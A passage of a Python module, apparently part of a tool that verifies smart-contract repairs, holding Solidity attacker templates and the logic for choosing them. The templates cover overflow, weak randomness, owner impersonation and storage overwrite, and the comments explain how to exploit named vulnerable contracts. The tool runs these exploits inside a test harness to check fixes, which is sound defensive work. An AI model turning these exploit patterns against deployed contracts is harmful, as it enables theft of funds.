    /// low word changing proves nothing. What proves it is the word taking the
    /// attacker's own value, the marker it passed or its own address: on `name_registrar`
    /// that value is the `unlocked` flag, and the call the flag was guarding succeeds.
    /// The low byte is set so that a marker landing in a `bool` reads true.
    uint256 internal constant MARK = 0x5011d5317ca11ed0000000000000000000000000000000000000000000000001;

    function attack(address t, uint256[] memory hint) external payable returns (bool) {
        if (_tryAs(t, address(0))) return true;
        for (uint256 i = 0; i < hint.length; ++i) {
            address who = address(uint160(hint[i]));
            if (_isUsableActor(who) && _tryAs(t, who)) return true;
        }
        return false;
    }

    function _tryAs(address t, address who) internal returns (bool) {
        bytes[2] memory calls = [__DRAIN_CALL_MARKED__, __DRAIN_CALL_SMALL__];
        for (uint256 c = 0; c < calls.length; ++c) {
            for (uint256 m = 0; m < 2; ++m) {
                if (_overwrites(t, who, calls[c], m == 0 ? 0 : __DRAIN_VALUE__)) return true;
            }
        }
        return false;
    }

    /// In a frame that always reverts, so an attempt that fails leaves nothing behind.
    function _overwrites(address t, address who, bytes memory payload, uint256 value)
        internal returns (bool)
    {
        (, bytes memory ret) = address(this).call(abi.encodeWithSelector(
            this.probeOverwrite.selector, t, who, payload, value));
        return ret.length == 32 && abi.decode(ret, (bool));
    }

    function probeOverwrite(address t, address who, bytes memory payload, uint256 value)
        external
    {
        require(msg.sender == address(this));
        uint256[8] memory pre;
        for (uint256 i = 0; i < 8; ++i) pre[i] = _word(t, i);
        if (who != address(0)) {
            _vmAddr().call(abi.encodeWithSignature("deal(address,uint256)", who, value + 1 ether));
            _actAs(who);
        }
        (bool ok, ) = t.call{value: value}(payload);
        _stopActing();
        bool found = false;
        uint256 me = uint160(who == address(0) ? address(this) : who);
        for (uint256 i = 0; ok && i < 8; ++i) {
            uint256 post = _word(t, i);
            if (post != pre[i] && (post == MARK || post == me)) found = true;
        }
        bytes memory out = abi.encode(found);
        assembly { revert(add(out, 32), mload(out)) }
    }

    function _word(address t, uint256 slot) internal returns (uint256) {
        (, bytes memory ret) = _vmAddr().call(abi.encodeWithSignature(
            "load(address,bytes32)", t, bytes32(slot)));
        return abi.decode(ret, (uint256));
    }

    receive() external payable {}
}
"""

TIMESTAMP_ATTACKER = _ATTACKER_HEADER + """
contract Attacker {
    /// Timestamp dependence pays out when a block-time condition happens to hold, so
    /// the exploit is simply to play at a moment the adversary chose. The harness does
    /// the choosing (`vm.warp`); this actor only has to place the bet and notice that it
    /// came out ahead.
    ///
    /// Two shapes appear in the corpus and both are tried: a named payable entrypoint
    /// (`play()`), and a bare value transfer for contracts whose game lives in the
    /// fallback. Stakes are tried in turn because these contracts demand an exact amount
    /// -- `require(msg.value == 10 ether)` is common -- and a wrong stake simply reverts.
    function attack(address t, uint256[] memory) external payable returns (bool) {
        uint256[3] memory stakes = [uint256(1 ether), 10 ether, 0.1 ether];
        for (uint256 i = 0; i < stakes.length; ++i) {
            if (_play(t, stakes[i], true)) return true;
            if (_play(t, stakes[i], false)) return true;
        }
        return false;
    }

    function _play(address t, uint256 stake, bool named) internal returns (bool) {
        if (address(this).balance < stake) return false;
        uint256 before = address(this).balance;
        bool ok;
        if (named) {
            (ok, ) = t.call{value: stake}(__FUND_CALL__);
        } else {
            (ok, ) = t.call{value: stake}("");
        }
        ok;
        return address(this).balance > before;
    }

    /// Trivial: payouts here arrive by `transfer`, which forwards 2300 gas.
    receive() external payable {}
}
"""


# Slither detector id -> adversarial actor. The planner picks the class from the finding
# that motivated the repair; unknown detectors fall back to reentrancy, the most common
# and the only one with an unambiguous exploit signature.
ARITHMETIC_ATTACKER = _ATTACKER_HEADER + """
contract Attacker {
    /// Demonstrates an unchecked accumulation by making it wrap.
    ///
    /// The exploit is calibrated rather than assumed. A small call establishes *which*
    /// storage word the entrypoint accumulates into and in which direction; the
    /// adversarial call then passes a near-maximal argument and the exploit is confirmed
    /// only if that same word moved the *wrong way*. On solc <0.8 `x += huge` wraps and
    /// the balance falls; with `require(x + v >= x)` the call reverts and nothing moves.
    ///
    /// "The call did not revert" would be far too weak here -- an entrypoint that
    /// ignores its argument satisfies it -- and a fixed magic value would miss any
    /// contract whose accumulator starts non-zero. Observing the wrap directly needs no
    /// per-contract knowledge and no source analysis.
    uint256 internal accSlot;
    bool internal accUp;          // the calibration moved the word upward

    function attack(address t, uint256[] memory) external payable returns (bool) {
        if (_wrapsWithoutTrace(t)) return true;
        if (_wrapsPastItsBound(t)) return true;
        if (_probe(t)) {
            uint256 before = uint256(vm_load(t, accSlot));
            (bool ok, ) = t.call(abi.encodeWithSignature(__ACC_SIG__, type(uint256).max));
            if (ok) {
                uint256 after_ = uint256(vm_load(t, accSlot));
                // The largest representable value can only move the word the *wrong*
                // way, and which way is wrong depends on the operation the calibration
                // observed. A checked implementation never reaches here either way.
                if (accUp ? after_ < before : after_ > before) return true;
            }
        }
        return false;
    }

    /// An underflow with no argument to make huge: `bonusCodes.length--` on an empty
    /// array. The round's own function is called with the actor's ordinary arguments --
    /// small amounts, so a plain setter cannot fake it -- and a storage word that was
    /// small and is now at least 2**255 has wrapped.
    ///
    /// Run first and without trace -- in a call to ourselves that always reverts, the
    /// answer coming out in the revert data -- because it must see the contract as it
    /// starts: the accumulator probe below pushes onto that very array, after which the
    /// pop no longer underflows. Leaving no trace also leaves every case the accumulator
    /// path demonstrated exactly as it was.
    /// Refused at a large amount and served at an impossible one.
    ///
    /// A bound is monotonic: what it refuses at 2^128 it refuses at 2^255, and a function
    /// that takes anything serves both. The one way to serve only the larger is for the
    /// amount to have wrapped on its way to the check. `BECToken.batchTransfer` multiplies
    /// before it compares, so two receivers and 2^255 make the amount 0, and the balance
    /// check passes; the actor had only ever sent ether-sized amounts, so one of the most
    /// expensive overflows on record was reported undecided.
    function _wrapsPastItsBound(address t) internal returns (bool) {
        if (!_serves(t, __DRAIN_CALL_LARGE__) && _serves(t, __DRAIN_CALL_HUGE__)) return true;
        return _fallsAsItGrows(t);
    }

    /// A bigger input leaving a smaller result, which the same reasoning rules out for
    /// anything that did not wrap. `count *= input` takes 2 to 2^129 and then to 0.
    function _fallsAsItGrows(address t) internal returns (bool) {
        (bool ok, uint256[8] memory large) = _wordsAfter(t, __DRAIN_CALL_LARGE__);
        if (!ok) return false;
        (bool served, uint256[8] memory huge) = _wordsAfter(t, __DRAIN_CALL_HUGE__);
        if (!served) return false;
        for (uint256 i = 0; i < 8; ++i) {
            if (large[i] > uint256(vm_load(t, i)) && huge[i] < large[i]) return true;
        }
        return false;
    }

    function _wordsAfter(address t, bytes memory payload)
        internal returns (bool ok, uint256[8] memory words)
    {
        (, bytes memory ret) = address(this).call(
            abi.encodeWithSelector(this.probeWords.selector, t, payload));
        if (ret.length != 288) return (false, words);
        (ok, words) = abi.decode(ret, (bool, uint256[8]));
    }

    function probeWords(address t, bytes memory payload) external {
        require(msg.sender == address(this));
        (bool ok, ) = t.call(payload);
        uint256[8] memory words;
        for (uint256 i = 0; i < 8; ++i) words[i] = uint256(vm_load(t, i));
        bytes memory out = abi.encode(ok, words);
        assembly { revert(add(out, 32), mload(out)) }
    }

    function _serves(address t, bytes memory payload) internal returns (bool) {
        (, bytes memory ret) = address(this).call(
            abi.encodeWithSelector(this.probeServes.selector, t, payload));
        return ret.length == 32 && abi.decode(ret, (bool));
    }

    function probeServes(address t, bytes memory payload) external {
        require(msg.sender == address(this));
        (bool ok, ) = t.call(payload);
        bytes memory out = abi.encode(ok);
        assembly { revert(add(out, 32), mload(out)) }
    }

    function _wrapsWithoutTrace(address t) internal returns (bool) {
        (, bytes memory ret) = address(this).call(
            abi.encodeWithSelector(this.probeWrap.selector, t));
        return ret.length == 32 && abi.decode(ret, (bool));
    }

    function probeWrap(address t) external {
        require(msg.sender == address(this));
        bytes memory out = abi.encode(_wrapsOnCall(t));
        assembly { revert(add(out, 32), mload(out)) }
    }

    function _wrapsOnCall(address t) internal returns (bool) {
        uint256[8] memory pre;
        for (uint256 i = 0; i < 8; ++i) pre[i] = uint256(vm_load(t, i));
        (bool ok, ) = t.call(__DRAIN_CALL__);
        if (!ok) return false;
        for (uint256 i = 0; i < 8; ++i) {
            uint256 post = uint256(vm_load(t, i));
            if (pre[i] < 2**128 && post >= 2**255) return true;
        }
        return false;
    }

    /// Which slot the entrypoint accumulates into, and in which direction.
    ///
    /// Looking only for a slot that *increased* halves the vulnerability class:
    /// `count -= input` decreases it, so the probe reported "nothing accumulates" and
    /// every underflow in SmartBugs -- `integer_overflow_minimal` is
    /// `uint count = 1; count -= input;` -- was called un-exploitable. Underflow is not
    /// a different bug from overflow, it is the same missing check on the other operator.
    /// Which slot the entrypoint accumulates into, and in which direction.
    ///
    /// Poked twice, because an accumulator responds to *every* call and a one-shot flag
    /// does not. Some contracts do not accumulate until a first transaction has set them
    /// up:
    ///
    ///     if (initialized == 0) { initialized = 1; return; }
    ///     count -= input;
    ///
    /// A single-call probe sees `initialized` move, calibrates on it, and then watches a
    /// slot the attack never touches -- reporting the contract clean. SmartBugs'
    /// `integer_overflow_multitx_*` are exactly that shape. Comparing the second call
    /// against the first ignores the flag, which by then has stopped moving, and finds
    /// the word that keeps changing.
    function _probe(address t) internal returns (bool) {
        (bool ok, ) = t.call(abi.encodeWithSignature(__ACC_SIG__, uint256(1)));
        if (!ok) return false;
        uint256[8] memory mid;
        for (uint256 i = 0; i < 8; ++i) mid[i] = uint256(vm_load(t, i));

        (ok, ) = t.call(abi.encodeWithSignature(__ACC_SIG__, uint256(1)));
        if (!ok) return false;
        for (uint256 i = 0; i < 8; ++i) {
            uint256 post = uint256(vm_load(t, i));
            if (post == mid[i]) continue;
            accSlot = i;
            accUp = post > mid[i];
            return true;
        }
        return false;
    }

    /// `vm.load` without importing forge-std, so the actor stays version-agnostic.
    function vm_load(address t, uint256 slot) internal returns (bytes32 out) {
        (bool ok, bytes memory ret) = address(uint160(uint256(keccak256("hevm cheat code"))))
            .call(abi.encodeWithSignature("load(address,bytes32)", t, bytes32(slot)));
        require(ok, "vm.load failed");
        out = abi.decode(ret, (bytes32));
    }

    receive() external payable {}
}
"""

# Chosen by the *repair being attempted*, not by the detector that fired.
#
# The detector table cannot cover arithmetic at all: Slither ships no integer-overflow
# detector for solc 0.4.x, which is exactly the code that has the bug, so a plan built
# from structural facts arrives with no matching detector and falls through to the
# reentrancy actor. That actor cannot demonstrate an overflow, so every arithmetic
# repair was rejected as vacuous -- 12 of 12 on the SmartBugs class -- and the reason
# looked like a property of the repair rather than of the actor table.
#
# The pattern states the intent directly and is always present, so it is consulted first.
# A pattern may call for more than one actor. `replace_weak_randomness` covers two
# shapes that need different approaches: a wager taking a number to guess, and a game
# with no argument at all -- SmartBugs' `lottery` pays out on `block.number % 2 == 0`
# through a bare `makeBet()`, so there is nothing to guess and the wager-shaped probe
# finds no entrypoint. The timestamp actor already knows how to place a bare bet, and
# since the obligation is existential it is enough for either to demonstrate divergence.
ATTACKER_BY_PATTERN: dict[str, tuple[str, ...]] = {
    "vuln.explicit_overflow_check": (ARITHMETIC_ATTACKER,),
    "vuln.check_return_value":      (UNCHECKED_CALL_ATTACKER,),
    "vuln.cei_reorder":             (REENTRANCY_ATTACKER,),
    "vuln.nonreentrant_guard":      (REENTRANCY_ATTACKER,),
    "vuln.access_control_modifier": (ACCESS_CONTROL_ATTACKER,),
    "vuln.unguarded_initializer":   (ACCESS_CONTROL_ATTACKER,),
    "vuln.replace_weak_randomness": (WEAK_RANDOMNESS_ATTACKER, TIMESTAMP_ATTACKER),
    "vuln.blockhash_window":        (STALE_BLOCKHASH_ATTACKER,),
    "vuln.pull_over_push":          (BLOCKING_PAYEE_ATTACKER,),
    "vuln.memory_for_local":        (STORAGE_ALIAS_ATTACKER,),
}

# Which repair decides the actor when a round plans several.
#
# Plan order does not: `vuln.explicit_overflow_check` is proposed for almost any
# arithmetic on a pre-0.8 compiler, so it says little about *this* function, while an
# access-control or reentrancy precondition is a structural finding about it. Taking the
# first mapped pattern gave `Missing.IamMissing()` -- a mistyped constructor anyone can
# call to seize the contract -- the arithmetic actor, which cannot demonstrate a
# takeover, so the round was undecided and the class stayed at 0%.
#
# Ambient patterns therefore rank last. Anything unlisted sorts after everything listed.
ACTOR_PRIORITY: tuple[str, ...] = (
    "vuln.cei_reorder",
    "vuln.nonreentrant_guard",
    "vuln.access_control_modifier",
    "vuln.unguarded_initializer",
    "vuln.replace_weak_randomness",
    "vuln.blockhash_window",
    "vuln.pull_over_push",
    "vuln.memory_for_local",
    "vuln.check_return_value",
    "vuln.explicit_overflow_check",
)

ATTACKER_BY_DETECTOR: dict[str, str] = {
    "reentrancy-eth": REENTRANCY_ATTACKER,
    "reentrancy-no-eth": REENTRANCY_ATTACKER,
    "reentrancy-benign": REENTRANCY_ATTACKER,
    "reentrancy-events": REENTRANCY_ATTACKER,
    "arbitrary-send": ACCESS_CONTROL_ATTACKER,
    "arbitrary-send-eth": ACCESS_CONTROL_ATTACKER,
    "suicidal": ACCESS_CONTROL_ATTACKER,
    "unprotected-upgrade": ACCESS_CONTROL_ATTACKER,
    "missing-zero-check": ACCESS_CONTROL_ATTACKER,
    "unchecked-lowlevel": UNCHECKED_CALL_ATTACKER,
    "unchecked-send": UNCHECKED_CALL_ATTACKER,
    "unchecked-transfer": UNCHECKED_CALL_ATTACKER,
    "uninitialized-storage": STORAGE_ALIAS_ATTACKER,
    "weak-prng": WEAK_RANDOMNESS_ATTACKER,
    "timestamp": TIMESTAMP_ATTACKER,
    "block-other-parameters": TIMESTAMP_ATTACKER,
}

ATTACKER_STUB = REENTRANCY_ATTACKER          # backwards-compatible alias


def select_attacker(findings: list[dict] | None,
                    fund_sig: str = "deposit()", drain_sig: str = "withdraw()",
                    fund_call: str = "", drain_call: str = "",
                    guess_sig: str = "guess(uint256)", stake: str = "1 ether",
                    lock_sig: str = "lockInGuess(bytes32)",
                    probe_payloads: str = "        payloads = new bytes[](0);\n",
                    pattern_ids: list[str] | None = None,
                    acc_sig: str = "", _preselected: str = "", drain_value: str = "0",
                    literal_callees: tuple[str, ...] = (),
                    drain_large: str = "", drain_huge: str = "",
                    drain_marked: str = "", drain_small: str = "") -> str:
    """Choose the adversarial actor, bound to this contract's actual entrypoints.

    The signatures used to be literal `deposit()` / `withdraw()`. That works on a fixture
    written to match and silently fails on everyone else's code: against a contract whose
    functions are `stake()` and `payout()` the attacker's calls all revert, no exploit is
    demonstrated, and the harness reports `adversarial_divergent = False` -- which the
    loop correctly reads as "this repair is vacuous" and rejects a perfectly good fix.
    The failure is silent because a non-exploitable original is a legitimate outcome.

    Placeholders are substituted rather than `.format`ed because the templates are full
    of Solidity braces.
    """
    src = _preselected or REENTRANCY_ATTACKER
    ranked = sorted((p for p in (pattern_ids or []) if p in ATTACKER_BY_PATTERN),
                    key=lambda p: ACTOR_PRIORITY.index(p) if p in ACTOR_PRIORITY
                    else len(ACTOR_PRIORITY))
    if _preselected:
        pass
    elif ranked:
        src = ATTACKER_BY_PATTERN[ranked[0]][0]
    else:
        for f in findings or []:
            chosen = ATTACKER_BY_DETECTOR.get(finding_facts(f)["detector"])
            if chosen:
                src = chosen
                break
    # `__FUND_SIG__` / `__DRAIN_SIG__` interpolate a *bare* signature and are only safe
    # inside an already-quoted context; `__FUND_CALL__` / `__DRAIN_CALL__` are complete
    # `abi.encodeWithSignature(...)` expressions. Mixing them up yields
    # `abi.encodeWithSignature(deposit())`, which does not compile.
    fund_call = fund_call or f'abi.encodeWithSignature("{fund_sig}")'
    drain_call = drain_call or f'abi.encodeWithSignature("{drain_sig}")'
    # Every actor gets the array helpers, since any of them may be handed an entrypoint
    # taking a list. Inserted before the contract's closing brace.
    if "_addrs()" not in src:
        src = src.rstrip()
        assert src.endswith("}"), "actor template must end with the contract's brace"
        src = src[:-1] + _ARRAY_HELPERS + "}\n"
    return (src.replace("__FUND_CALL__", fund_call)
               .replace("__DRAIN_CALL_LARGE__", drain_large or drain_call)
               .replace("__DRAIN_CALL_HUGE__", drain_huge or drain_call)
               .replace("__DRAIN_CALL_MARKED__", drain_marked or drain_call)
               .replace("__DRAIN_CALL_SMALL__", drain_small or drain_call)
               .replace("__DRAIN_CALL__", drain_call)
               .replace("__FUND_SIG__", fund_sig)
               .replace("__DRAIN_SIG__", drain_sig)
               .replace("__PROBE_PAYLOADS__", probe_payloads)
               .replace("__GUESS_SIG__", f'"{guess_sig}"')
               .replace("__LOCK_SIG__", f'"{lock_sig}"')
               .replace("__ACC_SIG__", f'"{acc_sig or "add(uint256)"}"')
               .replace("__DRAIN_VALUE__", drain_value)
               .replace("__LITERAL_CALLEES__", render_literal_callees(literal_callees))
               .replace("__STAKE__", stake))


def render_literal_callees(addresses: tuple[str, ...], limit: int = 4) -> str:
    """The addresses a contract names in its source, as a Solidity array.

    Padded to a full word: forty hex digits is an address literal to solc, which then
    demands a checksum these were never written with.
    """
    chosen = addresses[:limit]
    lines = [f"        address[] memory callees = new address[]({len(chosen)});\n"]
    lines += [f"        callees[{i}] = address(uint160(uint256(0x{a[2:].rjust(64, '0')})));\n"
              for i, a in enumerate(chosen)]
    return "".join(lines)


# How an adversarial actor fills a parameter it was not given a value for. An attacker
# crediting itself passes its own address; a withdrawal passes the amount it deposited.
# Both are the values a real exploit would use, which is why this is a heuristic worth
# having rather than a placeholder.
_ARRAY_HELPERS = """
    /// Act as somebody else, sender and origin together.
    ///
    /// Two vulnerability classes need this and neither can be reached without it.
    /// `require(tx.origin == owner)` is a vulnerability precisely because the owner can
    /// be induced to call an attacker's contract, which then calls the target with
    /// `tx.origin` still the owner. And in the unchecked-call class the payout is
    /// triggered by a legitimate, often owner-only operation, so an actor confined to
    /// calling as itself is stopped before the send is ever attempted.
    ///
    /// Doing it here rather than in the harness matters. An earlier version pranked
    /// once around the whole attempt, and a prank that also sets `tx.origin` stays
    /// active for the rest of the transaction -- so an actor's own `startPrank` was
    /// refused with "cannot override an ongoing prank" and its impersonation silently
    /// never happened. Owning the prank inside the actor keeps exactly one in play.
    function _actAs(address who) internal {
        _stopActing();
        _vmAddr().call(abi.encodeWithSignature(
            "startPrank(address,address)", who, who));
    }

    /// Somebody else's *transaction*, still the attacker's *call*.
    ///
    /// This is what phishing is, and the distinction decides the verdict.
    /// `require(tx.origin == owner)` passes because the owner started the transaction;
    /// a repair that moves to `msg.sender` still refuses, because the caller is the
    /// attacker. Impersonating the sender as well makes the *patched* contract accept
    /// too, and a correct repair is then reported as leaving the exploit open --
    /// `phishable` verified, and then stopped verifying, on exactly that mistake.
    function _actAsOrigin(address who) internal {
        _stopActing();
        _vmAddr().call(abi.encodeWithSignature(
            "startPrank(address,address)", address(this), who));
    }

    function _stopActing() internal {
        _vmAddr().call(abi.encodeWithSignature("stopPrank()"));
    }

    function _vmAddr() internal pure returns (address) {
        return address(uint160(uint256(keccak256("hevm cheat code"))));
    }

    /// The addresses a contract stores, which is where an owner lives.
    function _isUsableActor(address who) internal view returns (bool) {
        return who != address(0) && who != address(this);
    }

    /// One-element arrays, so a parameter of array type is encoded as an array.
    ///
    /// `_actor_arg` returned a bare `address(this)` for `address[]`. Because
    /// `abi.encodeWithSignature` is untyped that compiles, then encodes a scalar where
    /// the callee decodes a dynamic array -- so the call reverts on decode and the actor
    /// is blind to every entrypoint taking a list. That is not a rare shape: batch
    /// transfer functions like `transfer(address,address,address[],uint[])` are exactly
    /// where an unchecked call hides, and the vulnerable call goes to an address the
    /// *caller* supplies, which is the attacker's best position.
    function _addrs() internal view returns (address[] memory a) {
        a = new address[](1);
        a[0] = address(this);
    }

    function _pair() internal view returns (address[] memory a) {
        a = new address[](2);
        a[0] = address(this);
        a[1] = address(0xdead);
    }

    function _uints(uint256 v) internal pure returns (uint256[] memory a) {
        a = new uint256[](1);
        a[0] = v;
    }

    function _bools() internal pure returns (bool[] memory a) {
        a = new bool[](1);
        a[0] = true;
    }

    /// Let a second pass, from inside the actor.
    ///
    /// `Put` sets `acc.unlockTime = _unlockTime > now ? _unlockTime : now`, so even a
    /// zero argument locks the deposit until the current second -- and `Collect` guards
    /// on a strict `now > acc.unlockTime`. Funding and draining inside one `attack()`
    /// therefore always happen at the same timestamp and the withdrawal never opens.
    /// The harness's warp loop cannot help: it advances time *between* attempts, not
    /// within one. Waiting a block is not an exotic capability, and the cheatcode
    /// address is already reachable from here -- `_slot` reads storage through it.
    function _tick() internal {
        address vm_ = address(uint160(uint256(keccak256("hevm cheat code"))));
        (bool w, ) = vm_.call(abi.encodeWithSignature("warp(uint256)", block.timestamp + 1));
        // A block later is a block later: waiting advances the number as well as the
        // clock. `ETH_FUND.CashOut` gates on `block.number > lastBlock`, where
        // `lastBlock` was set by the attacker's own deposit, so advancing only the
        // timestamp left the withdrawal shut for the whole run.
        (bool r, ) = vm_.call(abi.encodeWithSignature("roll(uint256)", block.number + 1));
        w; r;                                  // cheatcodes; failure is not actionable
    }

    /// A deposit large enough to clear whatever minimum the contract enforces.
    ///
    /// A fixed 1 ether wager silently fails any contract with a threshold above it.
    /// SmartBugs' U_BANK holds `MinSum = 2 ether` in slot 2 and gates its withdrawal on
    /// `acc.balance >= MinSum`, so the attacker deposited, cleared nothing, and the
    /// round was recorded as the exploit being unreachable -- when the actor had simply
    /// brought too little money. The thresholds are already in `hint`: the harness reads
    /// the target's first storage words and hands them to every actor. Values above 100
    /// ether are ignored, since a slot that large is far more likely to be a balance, a
    /// supply or a packed word than a minimum anyone must meet.
    function _threshold(uint256[] memory hint) internal view returns (uint256 amount) {
        // The *smallest* threshold that still clears the default, not the largest.
        //
        // Taking the largest plausible slot overshoots badly: on a staking pool the
        // biggest slot is `totalStaked`, so the attacker matched the entire pool, and a
        // proportional payout then left it no profit to show. The point is to clear a
        // minimum like U_BANK's `MinSum`, and the smallest qualifying value does that
        // while staying close to the 1 ether default that already worked.
        amount = 0;
        for (uint256 i = 0; i < hint.length; ++i) {
            if (hint[i] >= 1 ether && hint[i] <= 100 ether) {
                if (amount == 0 || hint[i] < amount) amount = hint[i] + 1 wei;
            }
        }
        if (amount > address(this).balance) amount = 0;   // cannot afford it
    }
"""


#: Parameter names that mean "a point in time", not "an amount".
_TIME_LIKE = re.compile(
    r"(^|_)(unlock|lock|release|deadline|expiry|expire|start|end|until|when|"
    r"timestamp|time|date|maturity)", re.IGNORECASE)


def _actor_arg(solidity_type: str, amount_expr: str, name: str = "") -> str:
    t = solidity_type.strip()
    if t.startswith(("uint", "int")) and _TIME_LIKE.search(name or ""):
        # A deadline is not an amount. `Put(uint _unlockTime)` was funded with the wager
        # expression, so the attacker locked its own deposit until 10^18 seconds after
        # the epoch and `Collect` -- guarded by `now > acc.unlockTime` -- did nothing
        # for the rest of the run. SmartBugs' U_BANK is that shape, and the round was
        # reported undecided rather than as the actor locking itself out.
        return "0"
    if t.endswith("[]"):
        inner = t[:-2].strip()
        if inner.startswith("address"):
            return "_addrs()"
        if inner.startswith(("uint", "int")):
            return f"_uints({amount_expr})"
        if inner == "bool":
            return "_bools()"
        return f"new {t}(0)"          # correctly typed, even if empty
    if t.startswith("address"):
        return "address(this)"
    if t.startswith(("uint", "int")):
        return amount_expr
    if t == "bool":
        return "true"
    if t == "string":
        return '""'
    if t == "bytes":
        return 'hex""'
    if t.startswith("bytes"):
        return f"{t}(0)"
    return f"{t}(0)"


def attacker_payload(ep: Entrypoint | None, fallback_sig: str,
                     amount_expr: str = "1 ether") -> str:
    """Render the `abi.encodeWithSignature(...)` expression the actor should send.

    Restricting the actor to no-argument functions looked like a small simplification and
    is not: real vulnerable contracts overwhelmingly take arguments -- SmartBugs'
    `SimpleDAO` exposes `donate(address)` and `withdraw(uint256)` -- so the actor fell
    back to `deposit()` / `withdraw()`, both calls reverted, no exploit was demonstrated,
    and every correct repair on such a contract was rejected as vacuous.
    """
    if ep is None:
        return f'abi.encodeWithSignature("{fallback_sig}")'
    args = "".join(f", {_actor_arg(t, amount_expr, n)}" for t, n in ep.params)
    return f'abi.encodeWithSignature("{ep.sig}"{args})'


def render_probe_payloads(eps: list[Entrypoint], limit: int = 12) -> str:
    """A Solidity array of encoded calls to every state-mutating entrypoint.

    The access-control actor used to probe four hardcoded names -- `initialize`,
    `setOwner`, `transferOwnership`, `grantRole`. Those are the OpenZeppelin spellings;
    the contracts that actually carry this bug are pre-standard and name things whatever
    they like, so the probe missed the privileged function it was looking for.
    """
    targets = [e for e in eps if not e.is_view][:limit]
    if not targets:
        return "        payloads = new bytes[](0);\n"
    lines = [f"        payloads = new bytes[]({len(targets)});\n"]
    for i, e in enumerate(targets):
        args = "".join(f", {_actor_arg(t, '1 ether', n)}" for t, n in e.params)
        lines.append(f'        payloads[{i}] = abi.encodeWithSignature("{e.sig}"{args});\n')
    return "".join(lines)


def discover_accumulator(eps: list[Entrypoint]) -> Entrypoint | None:
    """A non-view entrypoint taking a single unsigned integer -- the accumulator shape.

    This is what `x += v` is reached through, and it is deliberately not restricted to
    payable functions the way `discover_guess` is: an overflow costs nothing to trigger,
    so the vulnerable entrypoints in this class take a plain argument and no value.
    """
    for e in eps:
        if e.is_view or len(e.params) != 1:
            continue
        t = e.params[0][0]
        if t.startswith("uint"):
            return e
    return None


def discover_guess(eps: list[Entrypoint]) -> Entrypoint | None:
    """A payable entrypoint taking a single numeric argument -- the shape of a wager.

    `guess(uint8)`, `play(uint256)`, `bet(uint256)`: the caller stakes value and names a
    number. Keying on the name instead would miss most of them.
    """
    for e in eps:
        if (e.is_payable and len(e.params) == 1
                and e.params[0][0].startswith(("uint", "int"))):
            return e
    return None


def discover_lock(eps: list[Entrypoint]) -> Entrypoint | None:
    """A payable entrypoint taking one 32-byte argument -- where a guess is locked in.

    `lockInGuess(bytes32)` is the shape; a single `uint` argument is accepted too, since
    the stale-blockhash actor only ever passes zero and the two encode identically.
    """
    for e in eps:
        if (e.is_payable and len(e.params) == 1
                and e.params[0][0] in ("bytes32", "uint256", "uint")):
            return e
    return None


def discover_actors(eps: list[Entrypoint],
                    drain_hint: str = "") -> tuple[Entrypoint | None, Entrypoint | None]:
    """Pick the (fund, drain) entrypoints the adversarial actor should drive.

    Fund: any payable entrypoint -- the way value gets in. No-argument ones are preferred
    because they need no guessing, but one taking arguments is far better than none.

    Drain: the function under repair if named, else **a function that sends ether out**.
    Selecting "any non-view, non-payable entrypoint" instead reads as a reasonable proxy
    and is not one: on `PERSONAL_BANK` it picks the setter `SetMinSum(uint256)` over the
    actual withdrawal `Collect(uint256)`, and it excludes `Collect` outright for being
    payable. The actor then drives a setter, takes no money, and every repair in the
    class is reported vacuous. Withdrawals are identified by behaviour, not by name or
    mutability.
    """
    payable_eps = [e for e in eps if e.is_payable]
    fund = next((e for e in payable_eps if not e.params), None) or (
        payable_eps[0] if payable_eps else None)

    drain = next((e for e in eps if e.sig == drain_hint), None)
    if drain is None:
        senders = [e for e in eps if e.sends_value and not e.is_view]
        # Prefer one that is not also the funder, so funding and draining are distinct
        # calls; fall back to it if the contract only has the one entrypoint.
        drain = next((e for e in senders if e is not fund), None) or (
            senders[0] if senders else None)
    if drain is None:
        drain = next((e for e in eps
                      if not e.is_view and not e.is_payable and e is not fund), None)
    return fund, drain


def discover_actor_signatures(eps: list[Entrypoint],
                              drain_hint: str = "") -> tuple[str, str]:
    """Signature-only view of `discover_actors`, kept for callers that want the names."""
    fund, drain = discover_actors(eps, drain_hint)
    return (fund.sig if fund else "deposit()",
            drain.sig if drain else "withdraw()")


def write_harness(out_dir: Path, name: str, source: str,
                  include_attacker: bool = False,
                  attacker_source: str | None = None) -> Path:
    out_dir.mkdir(parents=True, exist_ok=True)
    path = out_dir / f"{name}.t.sol"
    path.write_text(source)
    if include_attacker:
        (out_dir / "SolSmithAttacker.sol").write_text(
            attacker_source or REENTRANCY_ATTACKER)
    return path


# --------------------------------------------------------------------------------------
# End-to-end synthesis
# --------------------------------------------------------------------------------------

def synthesise(out_dir: Path | str, contract: str, mode: EquivalenceMode,
               original_source: str, patched_source: str,
               slither_contract=None, findings: list[dict] | None = None,
               pragma: str = "^0.8.20", n_slots: int = 16,
               drain_hint: str = "", pattern_ids: list[str] | None = None,
               chunk: int = CHUNK_ENTRYPOINTS) -> Path:
    """Write both contract variants, the attacker, and the harness. Returns its path.

    Both variants keep the original contract name and are disambiguated by import alias,
    which is why they must live in separate directories.
    """
    out_dir = Path(out_dir)
    orig_dir, patched_dir = out_dir / "orig", out_dir / "patched"
    orig_dir.mkdir(parents=True, exist_ok=True)
    patched_dir.mkdir(parents=True, exist_ok=True)
    (orig_dir / f"{contract}.sol").write_text(original_source)
    (patched_dir / f"{contract}.sol").write_text(patched_source)

    eps = entrypoints(slither_contract) if slither_contract is not None else []
    ctor_args = default_ctor_args(slither_contract) if slither_contract is not None else ""

    original = None
    if slither_contract is not None:
        try:
            original = _original_contract(orig_dir / f"{contract}.sol", contract,
                                          original_source)
        except Exception:                                         # noqa: BLE001
            original = None
    # The entrypoints are the *original's*. Taken from the patch, a function the patch
    # adds -- `withdrawOwed()` for a pull-payment repair -- was tested against an original
    # that has no such function, and its success read as the repair widening what the
    # contract accepts; and a function the patch removes or renames was never tested at
    # all, so a repair that deleted `withdraw()` passed. From the original, an added
    # function is out of scope and a removed one is still called, and refused. Falls back
    # to the patch's list when the original cannot be analysed, as before.
    if original is not None:
        orig_eps = entrypoints(original)
        if orig_eps:
            eps = orig_eps

    mapped = None
    if original is not None:
        try:
            mapped = layout_storage_helper(storage_layout(original),
                                           storage_layout(slither_contract))
        except Exception:                                         # noqa: BLE001
            # The raw sweep is what every harness used before; a layout that cannot be
            # read leaves the comparison exactly as strict as it was.
            mapped = None
    raw = _STORAGE_HELPER.format(n_slots=n_slots)

    def laid_out(src: str) -> str:
        if mapped is None:
            return src
        # Once per differential contract: `chunked` may render several.
        assert src.count(raw) >= 1, "storage helper not found"
